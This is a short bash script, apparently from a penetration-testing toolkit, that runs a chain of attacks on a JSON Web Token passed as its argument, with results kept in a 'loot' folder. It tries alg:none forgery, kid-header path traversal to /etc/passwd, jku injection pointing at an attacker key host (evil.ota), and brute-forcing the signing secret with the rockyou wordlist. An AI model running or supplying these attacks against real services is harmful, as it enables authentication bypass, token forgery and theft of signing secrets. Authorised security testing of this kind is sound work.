#!/usr/bin/env bash
set -u; J=${1:?token}; L=${WY_LOOT:-${WY_T:-/tmp/delen}/loot}; mkdir -p "$L"
echo "-- decode"; jwt_tool "$J" 2>&1 | grep -E '^\s*"' | head -8
echo "-- alg none"; jwt_tool "$J" -X a 2>&1 | grep -iE 'new|payload' | head -3
echo "-- kid traversal"; jwt_tool "$J" -I -hc kid -hv '../../../../etc/passwd' 2>&1 | grep -iE 'new' | head -2
echo "-- jku"; jwt_tool "$J" -X s -ju https://evil.ota/jwks.json 2>&1 | grep -iE 'new|jku' | head -2
echo "-- crack"; jwt_tool "$J" -d /usr/share/wordlists/rockyou.txt -C -p 1 2>&1 | grep -iE 'cracked|secret' | head -3
